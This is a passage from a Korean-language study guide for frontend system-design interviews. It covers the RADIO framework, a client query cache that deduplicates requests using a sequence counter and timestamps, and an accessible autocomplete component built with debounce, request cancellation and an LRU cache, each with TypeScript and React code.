1. **R — Requirements (요구사항 확정):** 핵심 기능 범위(Functional)와 함께 타깃 디바이스(모바일 저사양 여부), 네트워크 환경(오프라인 지원·실시간성), 성능 목표 등 비기능 요구사항(Non-Functional)을 먼저 못 박습니다.
2. **A — Architecture (고수준 아키텍처):** 렌더링 전략(RSC/SSR/CSR 경계), 상위 UI 컴포넌트 계층, UI State와 Server Cache 스토어의 책임 분리, 서버 통신 프로토콜(REST, SSE, WebSocket)을 정의합니다.
3. **D — Data Model (데이터 모델링):** 클라이언트가 보유할 엔티티 스키마, 정규화(Normalization) 테이블 구조, 파생 상태와 영속 캐시 메타데이터 필드를 설계합니다.
4. **I — Interface (인터페이스 계약):** 재사용 UI 컴포넌트의 외부 노출 `Props` 계약(제어/비제어 모드, 슬롯 구조)과 서버 HTTP API 시그니처(커서 페이지네이션, 필터 파라미터, 에러 포맷)를 TypeScript 인터페이스로 명세합니다.
5. **O — Optimizations (심화 최적화 및 품질):** 성능 지표(LCP, INP, CLS 방어 및 가상 스크롤), 네트워크 레이스 컨디션·캐시 무효화, 키보드 및 스크린 리더 접근성(a11y), 다국어(i18n), 웹 보안(XSS/CSRF)을 깊게 다룹니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
면접과 실무 설계에서 문제 유형에 따라 RADIO 각 단계의 시간 배분을 전략적으로 달리해야 합니다.
* **범용 UI 컴포넌트 설계 (Autocomplete, Modal, Carousel 등):** 특정 비즈니스 도메인 종속성이 없어야 하므로 **4단계 Interface(`Props` 확장성, 제어/비제어 지원)와 5단계 Optimizations(키보드 포커스 트랩, WAI-ARIA 역할)**에 가장 큰 비중을 둡니다.
* **대규모 애플리케이션 설계 (뉴스피드, 메신저, 대시보드 등):** 여러 화면에서 동일한 엔티티를 공유하고 변이시키므로 **2단계 Architecture(캐시 계층), 3단계 Data Model(상태 정규화), 4단계 API 페이지네이션 계약**에 비중을 집중합니다.

```typescript
// RADIO 3단계(Data Model) & 4단계(Interface) 명세 표준 예시: 실시간 피드 & 범용 UI 위젯 계약

// [Application 설계용] 서버 응답 DTO와 분리된 클라이언트 정규화 엔티티 모델
export interface UserEntity {
  readonly id: string;
  readonly handle: string;
  readonly avatarUrl: string;
}

export interface FeedPostEntity {
  readonly id: string;
  readonly authorId: string; // 중첩 객체 복제 대신 외래키(ID)만 참조
  readonly content: string;
  readonly createdAtIso: string;
  readonly likeCount: number;
  readonly viewerHasLiked: boolean;
}

// [Application 설계용] 네트워크 페이지네이션 요청/응답 API 계약
export interface FeedListRequest {
  readonly cursor?: string;
  readonly limit: number;
}

export interface FeedListResponse {
  readonly posts: readonly FeedPostEntity[];
  readonly users: readonly UserEntity[];
  readonly nextCursor: string | null;
  readonly hasMore: boolean;
}

// [UI Component 설계용] 제어(Controlled)와 비제어(Uncontrolled) 모드를 모두 지원하는 Props 계약
export interface DisclosureWidgetProps {
  readonly open?: boolean;                      // 제어 모드용 외부 상태
  readonly defaultOpen?: boolean;               // 비제어 모드용 초기값
  readonly onOpenChange?: (nextOpen: boolean) => void;
  readonly ariaLabel: string;                   // 접근성 필수 계약 강제
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** RADIO 프레임워크는 Requirements → Architecture → Data Model → Interface → Optimizations 5단계로 렌더링·상태·네트워크·접근성 트레이드오프를 체계화하는 프론트엔드 시스템 설계 표준입니다.
> * **[선택 기준 / 트레이드오프]** 앱 단위 설계(피드, 커머스)는 데이터 정규화와 캐시 정합성에, 공통 UI 컴포넌트 설계(자동완성, 날짜 선택기)는 제어/비제어 `Props` API 설계와 WAI-ARIA 키보드 접근성에 무게중심을 둡니다.
> * **[실무·코딩 체크리스트]** 설계 면접 시작 후 첫 3분 동안 질문 없이 곧바로 다이어그램을 그리지 말고, 반드시 모바일 비중·데이터 최대 건수·오프라인 요구 여부부터 질문해 Requirements를 좁혀야 합니다.

### 구획 9 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **UI State vs Server Cache State 분리** | 브라우저가 소유권을 갖는 동기적 UI 상태(`useState`, `Context`)와 원격 DB가 원본(SSOT)인 비동기 서버 스냅샷을 별도 계층으로 분리 관리 | 서버 데이터 스냅샷을 일반 전역 UI 상태에 혼재시키면 수명주기 만료·중복 요청 제거·백그라운드 재검증·낙관적 업데이트 복구가 누락되어 구형 데이터 잔류 유발 | 로컬·컨텍스트에는 UI State만 두고, 원격 데이터는 캐시 만료·중복 제거·재검증 규칙을 갖춘 전용 Server Cache 스토어로 분리 |
| **RADIO 5단계 설계 표준** | Requirements → Architecture → Data Model → Interface → Optimizations 순으로 렌더링·상태·네트워크·접근성 트레이드오프를 단계적 구조화 | 비기능 요구사항(모바일 비중, 데이터 최대 건수, 오프라인 지원) 확인 없이 바로 컴포넌트나 스토어부터 그리면 대용량 DOM 병목과 레이스 컨디션 누락 | 설계 시작 직후 질문으로 타깃 디바이스·규모·실시간성 경계를 확정(R)한 뒤 아키텍처·데이터 모델·계약·최적화를 전개 |
| **유형별 비중 배분 & Interface 계약** | 대규모 앱은 Architecture·Data Model(정규화)·커서 API에 집중하고, 범용 UI 위젯은 제어/비제어 `Props` 계약과 WAI-ARIA 접근성에 집중 | 공통 위젯을 제어(`open`) 전용 또는 비제어(`defaultOpen`) 전용으로만 만들거나 접근성 속성을 선택으로 두면 재사용성과 키보드 탐색 붕괴 | `open`·`defaultOpen`·`onOpenChange` 양방향 `Props`와 `ariaLabel` 필수 계약을 TypeScript 인터페이스로 강제 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 백엔드 시스템 설계와 비교할 때 프론트엔드 시스템 설계(RADIO)가 집중하는 핵심 차이는 무엇인가요?**
>   **A.** 백엔드가 트래픽 분산과 DB 샤딩·처리량에 집중한다면, 프론트엔드 설계는 단일 디바이스 안에서의 렌더링 프레임 방어, 네트워크 지연 은폐, 상태 정합성, 그리고 접근성(a11y) 트레이드오프를 구조화하는 데 집중합니다.
> * **Q. 대규모 앱 설계 문제와 범용 UI 컴포넌트 설계 문제는 RADIO 단계의 비중을 어떻게 다르게 배분해야 하나요?**
>   **A.** 뉴스피드·메신저 같은 앱 설계는 여러 화면이 공유하는 엔티티를 다루므로 Architecture(캐시 계층), Data Model(정규화), 커서 페이지네이션 API에 집중하고, Autocomplete·Modal 같은 범용 위젯은 제어/비제어 `Props` 계약(Interface)과 WAI-ARIA 키보드 접근성(Optimizations)에 가장 큰 비중을 둡니다.
> * **Q. UI State와 Server Cache State를 같은 상태 저장소 패턴으로 취급하면 실무에서 어떤 문제가 생기나요?**
>   **A.** Server Cache State는 원격 DB가 원본(SSOT)인 임시 비동기 스냅샷이므로, 브라우저가 소유하는 동기적 UI State와 분리하지 않으면 캐시 만료·중복 요청 제거·백그라운드 재검증·낙관적 업데이트 롤백 규칙이 쉽게 누락됩니다.

---

## 구획 10. 비동기 네트워크 제어와 클라이언트 캐시 · 자동완성 엔지니어링 (`9.1 → 9.2`)

<a id="swr-mutate-and-deduping-interval-seq"></a>
### `9.1` 명령형 `mutate`와 선언형 `dedupingInterval` 통합 (`seq` 단조 카운터 + `populatedAt` 벽시계)

**인과 도입**
RADIO의 2·3단계를 따라 클라이언트 데이터 캐시 계층(SWR, TanStack Query 등)을 설계할 때 가장 까다로운 엔지니어링 지점은 **두 가지 서로 다른 쓰기·읽기 경로가 하나의 외부 캐시 스토어에서 만날 때**입니다. 사용자가 링크 위에 마우스를 올렸을 때 라우트 이동 전에 데이터를 미리 채워 넣는 **명령형 쓰기(`mutate(key, data)`)**와, 페이지 전환 직후 마운트된 컴포넌트가 `useSyncExternalStore`로 캐시를 구독하며 중복 네트워크 요청을 억제하는 **선언형 훅의 중복 제거 윈도우(`dedupingInterval`)**를 결함 없이 통합해야 합니다.

**내부 동작과 불변식**
비동기 캐시 엔진이 정합성과 성능을 모두 지키려면 **서로 역할이 다른 두 종류의 시간 메타데이터**를 캐시 엔트리에 반드시 분리해 기록해야 합니다.

1. **레이스 컨디션 방어용 단조 증가 카운터 (`seq = ++globalCounter`):**
   동일한 키(`/api/profile`)에 대해 요청 #1이 먼저 출발하고 직후 요청 #2가 출발했는데, 네트워크 경로 차이로 요청 #2가 먼저 도착하고 구형 요청 #1이 뒤늦게 도착할 수 있습니다. 이때 구형 응답이 최신 캐시를 덮어쓰지 못하게 막으려면 요청마다 `1, 2, 3...`으로 증가하는 **단조 시퀀스 번호(`seq`)**를 매겨 `incomingSeq < currentEntry.seq`인 응답을 폐기해야 합니다.
2. **단조 카운터의 한계와 신선도 측정용 벽시계 타임스탬프 (`populatedAt = Date.now()`):**
   문제는 단조 카운터(`seq = 42`)만으로는 **그 데이터가 "0.01초 전에 채워졌는지, 10분 전에 채워졌는지" 물리적 경과 시간(Freshness)을 전혀 알 수 없다**는 점입니다.
   라우트 전환 직전 명령형 `mutate(key, prefetchedData, { revalidate: false })`로 캐시를 시드(Seed)한 뒤 새 화면 컴포넌트가 마운트되어 선언형 훅(`useCachedQuery(key)`)을 실행하면, 훅은 현재 시각이 중복 요청 금지 구간인 `dedupingInterval`(예: `2000ms`) 이내인지 판별해야 합니다.
   따라서 명령형 `mutate`와 네트워크 응답 쓰기 양쪽 모두 캐시에 데이터를 기록하는 순간 별도의 벽시계 타임스탬프 **`populatedAt = Date.now()`**를 함께 찍어야 하며, 선언형 훅의 `useSyncExternalStore` `getSnapshot`과 마운트·포커스 시점의 재검증기(`revalidate`) 양쪽 모두가 **`Date.now() - entry.populatedAt < dedupingInterval`** 불변식을 동일하게 참조해 불필요한 재요청을 차단해야 합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
만약 명령형 `mutate`에서 데이터와 `seq`만 갱신하고 `populatedAt` 기록을 누락하거나 마운트 재검증기가 이를 확인하지 않으면, 링크 호버 시점에 애써 프리페치(Prefetch)나 낙관적 업데이트를 해 두었는데도 **새 페이지에 진입해 하위 컴포넌트 5개가 마운트되는 순간 똑같은 `GET` 요청이 즉시 중복 발사되는 Request Waterfall / Thundering Herd(우르르 몰려가는 중복 요청) 버그**가 터집니다. 반대로 `performance.now()` 대신 `Date.now()` 벽시계를 쓰면 단위 테스트 환경의 가짜 타이머(`vi.useFakeTimers()`)와 자연스럽게 호환되는 실무적 이점이 있으나, 사용자 기기의 시스템 시계가 수동 조작이나 NTP 동기화로 과거로 점프할 경우 일시적으로 재검증이 늦어질 수 있다는 트레이드오프까지 인지하고 방어 조건(`elapsed >= 0`)을 넣으면 완벽합니다.

```tsx
import { useEffect, useSyncExternalStore } from 'react';

export interface CacheEntry<T = unknown> {
  readonly data: T;
  readonly seq: number;         // 구형 응답 덮어쓰기(Race Condition) 차단용 단조 증가 번호
  readonly populatedAt: number; // dedupingInterval 경과 시간 판별용 벽시계 타임스탬프(ms)
}

export class ClientQueryStore {
  private cache = new Map<string, CacheEntry>();
  private inflight = new Map<string, Promise<unknown>>();
  private listeners = new Set<() => void>();
  private monotonicSeq = 0;

  subscribe = (listener: () => void): (() => void) => {
    this.listeners.add(listener);
    return () => this.listeners.delete(listener);
  };

  private notify(): void {
    this.listeners.forEach((l) => l());
  }

  nextSequence(): number {
    this.monotonicSeq += 1;
    return this.monotonicSeq;
  }

  getEntry<T>(key: string): CacheEntry<T> | undefined {
    return this.cache.get(key) as CacheEntry<T> | undefined;
  }

  // 신선도(중복 제거 윈도우 내 여부) 판정: 시계 역행(elapsed < 0) 방어 포함
  isWithinDedupWindow(key: string, dedupingIntervalMs: number): boolean {
    const entry = this.cache.get(key);
    if (!entry) return false;
    const elapsed = Date.now() - entry.populatedAt;
    return elapsed >= 0 && elapsed < dedupingIntervalMs;
  }

  // 1. 명령형 쓰기(Prefetch 시딩 / 낙관적 업데이트): seq와 populatedAt을 동시에 기록!
  mutateImperative<T>(key: string, data: T): void {
    const seq = this.nextSequence();
    this.cache.set(key, {
      data,
      seq,
      populatedAt: Date.now(),
    });
    this.notify();
  }

  // 2. 선언형 재검증(Revalidate): dedupingInterval 이내면 네트워크 요청을 즉시 건너뜀
  async revalidate<T>(
    key: string,
    fetcher: () => Promise<T>,
    dedupingIntervalMs = 2000,
  ): Promise<T> {
    const existing = this.getEntry<T>(key);
    if (existing && this.isWithinDedupWindow(key, dedupingIntervalMs)) {
      return existing.data;
    }

    // 동일 키로 이미 날아가고 있는 진행 중 요청이 있으면 Promise 자체를 공유(In-flight Dedup)
    const pending = this.inflight.get(key) as Promise<T> | undefined;
    if (pending) return pending;

    const requestSeq = this.nextSequence();
    const task = fetcher()
      .then((freshData) => {
        const latest = this.cache.get(key);
        // [레이스 컨디션 방어] 내 요청이 날아가는 사이 더 최신 mutate나 응답(더 큰 seq)이 들어왔다면 폐기!
        if (!latest || requestSeq >= latest.seq) {
          this.cache.set(key, {
            data: freshData,
            seq: requestSeq,
            populatedAt: Date.now(),
          });
          this.notify();
        }
        return freshData;
      })
      .finally(() => {
        this.inflight.delete(key);
      });

    this.inflight.set(key, task);
    return task;
  }
}

// 선언형 소비 Hook: 마운트 시에도 populatedAt 기준 dedupingInterval을 존중함
export function useDedupedQuery<T>(
  store: ClientQueryStore,
  key: string,
  fetcher: () => Promise<T>,
  dedupingIntervalMs = 2000,
): { readonly data: T | undefined; readonly isFresh: boolean } {
  const entry = useSyncExternalStore(
    store.subscribe,
    () => store.getEntry<T>(key),
    () => store.getEntry<T>(key),
  );

  useEffect(() => {
    // 직전에 명령형 mutate로 시드되었다면 dedupingInterval 동안 중복 GET을 발사하지 않음
    if (!store.isWithinDedupWindow(key, dedupingIntervalMs)) {
      void store.revalidate(key, fetcher, dedupingIntervalMs);
    }
  }, [store, key, fetcher, dedupingIntervalMs]);

  return {
    data: entry?.data,
    isFresh: store.isWithinDedupWindow(key, dedupingIntervalMs),
  };
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 비동기 응답 역전을 막는 단조 증가 카운터(`seq`)는 선후 순서만 알 수 있을 뿐 경과 시간을 측정할 수 없으므로, 명령형 `mutate`로 채운 캐시의 신선도를 선언형 훅의 스냅샷과 재검증기에서 판별해 중복 요청을 막으려면 별도의 벽시계 타임스탬프(`populatedAt`)를 함께 기록해야 합니다.
> * **[선택 기준 / 트레이드오프]** 진행 중인 동일 요청 병합(`inflight` Map)은 동시 마운트 중복을 막고 `populatedAt` 기반 `dedupingInterval`은 시간차를 둔 연쇄 마운트 중복을 막으므로 두 계층을 함께 두어야 완전한 중복 제거가 성립합니다.
> * **[실무·코딩 체크리스트]** 낙관적 업데이트(`mutate`) 직후에 출발해 두었던 구형 `GET` 응답이 도착해 낙관적 상태를 옛날 값으로 되돌려버리는 현상은 `requestSeq < latest.seq` 조건 하나로 깔끔히 차단됩니다.

---

<a id="autocomplete-debounce-abort-lru-combobox"></a>
### `9.2` 검색 Autocomplete(자동완성) 실전 설계: Debounce, `AbortController`, LRU 캐시, `combobox` ARIA

**인과 도입**
프론트엔드 라이브 코딩과 시스템 설계 면접 전체를 통틀어 출제 빈도 1위인 문제가 바로 **검색 자동완성(Autocomplete / Typeahead) 컴포넌트**입니다. 겉보기에는 입력창 하나와 목록 하나뿐인 단순한 위젯 같지만, 이 작은 상자 안에 **타이핑 빈도 제어, 비동기 네트워크 레이스 컨디션, 메모리 제한 클라이언트 캐시, 키보드·스크린 리더 접근성** 네 가지 핵심 엔지니어링 과제가 압축되어 있기 때문입니다.

**선행 기저: `Debounce`(디바운스)와 `AbortController` 요청 취소**
프론트엔드 경험이 없는 TypeScript 개발자를 위해 두 가지 필수 제어 메커니즘을 먼저 정의합니다.
* **Debounce vs Throttle:** 사용자가 `"react"` 다섯 글자를 200ms 동안 연속 타이핑할 때 글자마다 서버로 API 요청을 쏘면 5번의 요청이 나가 서버 부하가 폭증합니다. **Debounce**는 이벤트가 발생할 때마다 기존 타이머를 취소하고 새로 타이머(예: `250ms`)를 걸어, **사용자의 손가락이 멈춘 뒤 딱 마지막 1번만 실행**하는 기법입니다. (반면 일정 주기마다 규칙적으로 1번씩 실행을 허용하는 것은 **Throttle**로, 스크롤·리사이즈 이벤트에 주로 쓰입니다.)
* **`AbortController`와 `AbortSignal`:** 표준 `fetch(url, { signal })` API에 `controller.signal`을 연결해 두면, 응답이 오기 전에 `controller.abort()`를 호출하는 순간 브라우저 네트워크 계층에서 **진행 중인 HTTP 요청을 즉시 취소**하고 해당 Promise를 `DOMException(name: 'AbortError')`로 거부(Reject)시킵니다.

**내부 동작과 불변식**
완성도 높은 Autocomplete 위젯은 다음 4가지 불변식을 동시에 충족해야 합니다.

1. **`AbortController` 기반 네트워크 레이스 컨디션 차단:**
   Debounce(`250ms`)를 걸더라도 레이스 컨디션은 여전히 발생합니다. 사용자가 `"rea"`를 치고 잠깐 멈춰 요청 A가 출발한 직후 `"react"`를 마저 쳐서 요청 B가 출발했을 때, 서버에서 후보가 훨씬 많은 `"rea"` 검색이 더 오래 걸려 **요청 B(`"react"`) 응답이 먼저 도착하고 뒤늦게 요청 A(`"rea"`) 응답이 도착하면 입력창에는 `"react"`가 적혀 있는데 드롭다운 목록은 옛날 `"rea"` 결과로 덮어써집니다**. 새 요청을 출발시키기 직전에 직전 `AbortController.abort()`를 호출하면 구형 요청 자체가 취소되어 순서 역전과 대역폭 낭비를 동시에 막을 수 있습니다.
2. **정규화 키 기반 바운디드(LRU) 메모리 캐시:**
   `"React "`와 `"react"`는 동일한 질의이므로 `query.trim().toLowerCase()`로 키를 정규화해 `Map`에 캐싱하면, 사용자가 글자를 지우며(Backspace) 이전 검색어로 돌아갈 때 네트워크 지연 `0ms`로 즉시 결과를 보여줍니다. 단, 캐시를 무한정 쌓으면 장시간 탭을 켜둔 사용자의 브라우저 메모리가 누수되므로 최대 엔트리 개수(예: **LRU 100건**)를 넘기면 가장 오래전에 조회된 항목부터 밀어내야 합니다(JS의 `Map`은 삽입 순서를 보장하므로 조회 시 삭제 후 재삽입하면 `O(1)` LRU 캐시가 됩니다).
3. **WAI-ARIA `combobox` 계약과 키보드 내비게이션:**
   마우스 없이 키보드(`ArrowDown`, `ArrowUp`, `Enter`, `Escape`)와 스크린 리더만으로도 모든 후보를 탐색·선택할 수 있어야 합니다.
   * `<input>`에는 `role="combobox"`, `aria-expanded={isOpen}`, 목록 ID를 가리키는 `aria-controls`, 그리고 **실제 DOM 포커스는 입력창에 그대로 유지한 채 스크린 리더에게 현재 화살표로 하이라이트된 후보 항목의 ID를 알려주는 `aria-activedescendant`**를 연결합니다.
   * 후보 `<ul>`에는 `role="listbox"`, 각 `<li>`에는 고유 `id`와 `role="option"`, `aria-selected`를 부여합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무 구현에서 가장 흔히 놓치는 버그는 `controller.abort()`로 정상 취소된 요청이 `catch (err)` 블록으로 떨어질 때 이를 **실제 네트워크 장애 에러로 오인해 화면에 빨간색 `"검색 실패"` 에러 메시지를 띄워버리는 실수**입니다. 반드시 `err instanceof DOMException && err.name === 'AbortError'`를 분기해 조용히 무시해야 하며, 아래 코드는 라이브 코딩 면접에서 외부 라이브러리 없이 바로 작성할 수 있는 풀스펙 레퍼런스입니다.

```tsx
import { useEffect, useId, useMemo, useRef, useState, type KeyboardEvent } from 'react';

// 1. O(1) 메모리 상한 LRU 캐시 + AbortController 레이스 컨디션 차단 페처
export function createAutocompleteClient(maxCacheEntries = 100) {
  const lruCache = new Map<string, readonly string[]>();
  let activeController: AbortController | null = null;

  function readLru(key: string): readonly string[] | undefined {
    const hit = lruCache.get(key);
    if (!hit) return undefined;
    // 최근 조회된 키를 Map의 맨 뒤(최신 위치)로 갱신
    lruCache.delete(key);
    lruCache.set(key, hit);
    return hit;
  }

  function writeLru(key: string, value: readonly string[]): void {
    if (lruCache.has(key)) lruCache.delete(key);
    else if (lruCache.size >= maxCacheEntries) {
      // 가장 오래된 첫 번째 키(Map.keys().next()) 제거 -> 메모리 누수 차단
      const oldestKey = lruCache.keys().next().value;
      if (oldestKey !== undefined) lruCache.delete(oldestKey);
    }
    lruCache.set(key, value);
  }

  return {
    cancelPending() {
      activeController?.abort();
      activeController = null;
    },
    async search(rawQuery: string): Promise<readonly string[]> {
      const normalized = rawQuery.trim().toLowerCase();
      if (!normalized) {
        this.cancelPending();
        return [];
      }

      const cached = readLru(normalized);
      if (cached) {
        this.cancelPending();
        return cached;
      }

      // 이전 미완료 요청 즉시 취소 -> 구형 응답 덮어쓰기(Race Condition) 차단
      this.cancelPending();
      const controller = new AbortController();
      activeController = controller;

      const res = await fetch(`/api/suggest?q=${encodeURIComponent(normalized)}`, {
        signal: controller.signal,
      });
      if (!res.ok) throw new Error(`HTTP ${res.status}`);

      const items = (await res.json()) as readonly string[];
      writeLru(normalized, items);
      return items;
    },
  };
}

// 2. Debounce + 키보드 내비게이션 + WAI-ARIA combobox 표준 컴포넌트
export function AccessibleAutocomplete({
  onSelect,
  debounceMs = 250,
}: {
  readonly onSelect: (selected: string) => void;
  readonly debounceMs?: number;
}) {
  const listboxId = useId();
  const client = useMemo(() => createAutocompleteClient(100), []);

  const [query, setQuery] = useState('');
  const [items, setItems] = useState<readonly string[]>([]);
  const [activeIndex, setActiveIndex] = useState(-1);
  const [isOpen, setIsOpen] = useState(false);

  // Latest Ref 패턴(Part 3.3)으로 onSelect 참조 안정화
  const onSelectRef = useRef(onSelect);
  useEffect(() => {
    onSelectRef.current = onSelect;
  }, [onSelect]);

  useEffect(() => {
    const trimmed = query.trim();
    if (!trimmed) {
      client.cancelPending();
      setItems([]);
      setIsOpen(false);
      setActiveIndex(-1);
      return;
    }

    const timerId = window.setTimeout(() => {
      client
        .search(trimmed)
        .then((results) => {
          setItems(results);
          setIsOpen(results.length > 0);
          setActiveIndex(-1);
        })
        .catch((err: unknown) => {
          // 의도된 이전 요청 취소(AbortError)는 에러 상태로 취급하지 않음!
          if (err instanceof DOMException && err.name === 'AbortError') return;
          setItems([]);
          setIsOpen(false);
        });
    }, debounceMs);

    return () => {
      window.clearTimeout(timerId);
    };
  }, [query, debounceMs, client]);

  // 언마운트 시 진행 중인 네트워크 요청 정리
  useEffect(() => () => client.cancelPending(), [client]);

  function handleKeyDown(e: KeyboardEvent<HTMLInputElement>) {
    if (!isOpen || items.length === 0) return;

    if (e.key === 'ArrowDown') {
      e.preventDefault(); // 커서가 문자열 맨 끝으로 이동하는 기본 동작 방지
      setActiveIndex((prev) => (prev + 1) % items.length);
    } else if (e.key === 'ArrowUp') {
      e.preventDefault();
      setActiveIndex((prev) => (prev <= 0 ? items.length - 1 : prev - 1));
    } else if (e.key === 'Enter' && activeIndex >= 0) {
      e.preventDefault();
      const chosen = items[activeIndex];
      setQuery(chosen);
      setIsOpen(false);
      onSelectRef.current(chosen);
    } else if (e.key === 'Escape') {
      setIsOpen(false);
      setActiveIndex(-1);
    }
  }

  const activeOptionId = activeIndex >= 0 ? `${listboxId}-opt-${activeIndex}` : undefined;

  return (
    <div>
      <input
        type="text"
        role="combobox"
        aria-autocomplete="list"
        aria-expanded={isOpen}
        aria-controls={listboxId}
        aria-activedescendant={activeOptionId}
        value={query}
        onChange={(e) => setQuery(e.target.value)}
        onKeyDown={handleKeyDown}
        placeholder="검색어를 입력하세요..."
      />

      {isOpen && (
        <ul id={listboxId} role="listbox">
          {items.map((item, index) => (
            <li
              key={item}
              id={`${listboxId}-opt-${index}`}
              role="option"
              aria-selected={index === activeIndex}
              onMouseDown={(e) => {
                // blur보다 먼저 실행되어 포커스 유실로 인한 클릭 씹힘 방지
                e.preventDefault();
                setQuery(item);
                setIsOpen(false);
                onSelectRef.current(item);
              }}
            >
              {item}
            </li>
          ))}
        </ul>
      )}
    </div>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 자동완성은 Debounce로 타이핑 중 요청 폭증을 줄이고, `AbortController`로 이전 미완료 요청을 취소해 응답 역전 레이스 컨디션을 막으며, 정규화 키 기반 LRU 캐시와 `combobox` ARIA(`aria-activedescendant`)로 응답성과 키보드 접근성을 완성합니다.
> * **[선택 기준 / 트레이드오프]** Debounce 시간은 `200~300ms`가 체감 반응성과 서버 비용의 균형점이며, 캐시 히트 시에는 Debounce 타이머를 기다리지 않고 즉시 반환하도록 고도화하면 백스페이스 체감 속도를 한 단계 더 끌어올릴 수 있습니다.
> * **[실무·코딩 체크리스트]** 한글·일본어 조합형 문자(IME) 입력 중 `Enter`를 눌렀을 때 글자 조합 확정 이벤트와 항목 선택 이벤트가 중복 실행되지 않도록 실무에서는 `e.nativeEvent.isComposing` 가드를 함께 확인합니다.

### 구획 10 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **명령형 `mutate` · `dedupingInterval` 통합** | 레이스 컨디션 차단용 단조 카운터(`seq`)와 신선도 판별용 벽시계(`populatedAt = Date.now()`)를 캐시 엔트리에 함께 기록 | 프리페치 `mutate` 시 `populatedAt`이나 윈도우 검사를 누락하면 새 페이지 마운트 직후 하위 컴포넌트마다 동일 `GET` 요청이 중복 발사(Thundering Herd) | `requestSeq >= latest.seq`로 구형 응답을 폐기하고, `inflight` Map 동시 병합과 `elapsed >= 0 && elapsed < dedupingIntervalMs` 가드를 함께 적용 |
| **Debounce + `AbortController` 요청 취소** | `200~300ms` Debounce로 입력 중 API 호출 폭증을 막고, 새 요청 직전 이전 `AbortController.abort()`로 미완료 구형 요청을 네트워크 계층에서 취소 | Debounce만 걸면 먼저 출발한 `"rea"` 응답이 나중 `"react"` 응답보다 늦게 도착해 드롭다운을 덮어쓰고, `AbortError` 미분기 시 거짓 실패 에러 노출 | `catch` 블록에서 `err instanceof DOMException && err.name === 'AbortError'`를 조용히 무시하고 언마운트 시에도 `cancelPending()` 호출 |
| **정규화 키 기반 `O(1)` LRU 메모리 캐시** | `query.trim().toLowerCase()` 정규화 키로 `Map`에 저장하되 조회 시 삭제 후 재삽입하고 상한(예: 100건) 초과 시 `Map.keys().next().value` 제거 | 공백·대소문자만 다른 질의를 중복 요청하거나, 캐시 크기 상한 없이 누적해 장시간 열린 탭에서 브라우저 메모리 누수 발생 | 정규화 키로 백스페이스 재입력에 `0ms` 캐시 응답을 반환하고 바운디드 LRU 상한으로 메모리 점유 제한 |
| **`combobox` ARIA 및 키보드·IME 방어** | `<input>`에 `role="combobox"`, `aria-expanded`, `aria-controls`, `aria-activedescendant`를 부여해 DOM 포커스를 입력창에 유지한 채 옵션 탐색 | 항목 클릭 시 `onClick`만 쓰면 입력창 `blur`가 먼저 실행되어 클릭이 씹히고, 한글 IME 조합 중 `Enter` 입력 시 조합 확정과 항목 선택이 이중 실행 | 옵션 선택은 `onMouseDown`에서 `e.preventDefault()`로 포커스 유실을 막고, 키보드 핸들러에 `ArrowDown`/`ArrowUp` 기본 동작 차단 및 `e.nativeEvent.isComposing` 가드 적용 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 비동기 캐시 스토어에서 단조 증가 카운터(`seq`)만으로는 왜 명령형 `mutate`와 `dedupingInterval`을 통합할 수 없나요?**
>   **A.** `seq`는 요청과 응답의 선후 순서만 판별할 뿐 물리적 경과 시간을 측정할 수 없으므로, 캐시에 기록하는 순간 벽시계 타임스탬프(`populatedAt = Date.now()`)를 함께 남겨야 선언형 훅과 재검증기가 `dedupingInterval` 이내의 신선도를 판정해 중복 `GET` 요청을 건너뛸 수 있습니다.
> * **Q. 자동완성에 `250ms` Debounce를 적용했는데도 왜 `AbortController` 요청 취소가 추가로 필요한가요?**
>   **A.** 사용자가 잠깐 멈춰 `"rea"` 요청이 출발한 뒤 `"react"` 요청이 이어졌을 때 서버 처리 시간 차이로 구형 `"rea"` 응답이 늦게 도착할 수 있으므로, 새 요청 전에 직전 요청을 `abort()`해 응답 역전 덮어쓰기를 차단해야 합니다.
> * **Q. `combobox` 자동완성에서 화살표 키로 후보를 이동할 때 실제 DOM 포커스를 `<li>`로 옮기지 않고 `aria-activedescendant`를 쓰는 이유는 무엇인가요?**
>   **A.** 탐색 중에도 실제 DOM 포커스를 `<input>`에 유지해야 사용자가 흐름이 끊기지 않고 추가 타이핑이나 백스페이스로 검색어를 수정할 수 있으며, 동시에 스크린 리더에는 현재 하이라이트된 `option`의 ID를 전달할 수 있습니다.

---

## 구획 11. 대용량 실시간 피드 정규화와 가상 스크롤(Virtualization) (`9.7 → 10.0`)

<a id="normalized-feed-and-cursor-pagination"></a>
### `9.7` 클라이언트 상태 정규화(`byId` / `allIds`)와 `IntersectionObserver` Cursor Pagination

**인과 도입**
SNS 뉴스피드, 커머스 타임라인, 이슈 트래커처럼 실시간으로 새 항목이 유입되고 무한 스크롤로 수천 개의 게시글을 탐색하는 애플리케이션에서는 두 가지 데이터 설계 결함이 치명상을 입힙니다. 첫째는 서버 JSON 배열을 중첩된 형태 그대로 상태에 넣어 생기는 **중복 엔티티 불일치**이고, 둘째는 전통적인 페이지 번호(`?page=2`) 조회에서 생기는 **실시간 피드 항목 중복·누락**입니다.

**선행 기저: `IntersectionObserver`를 통한 비동기 뷰포트 교차 감지**
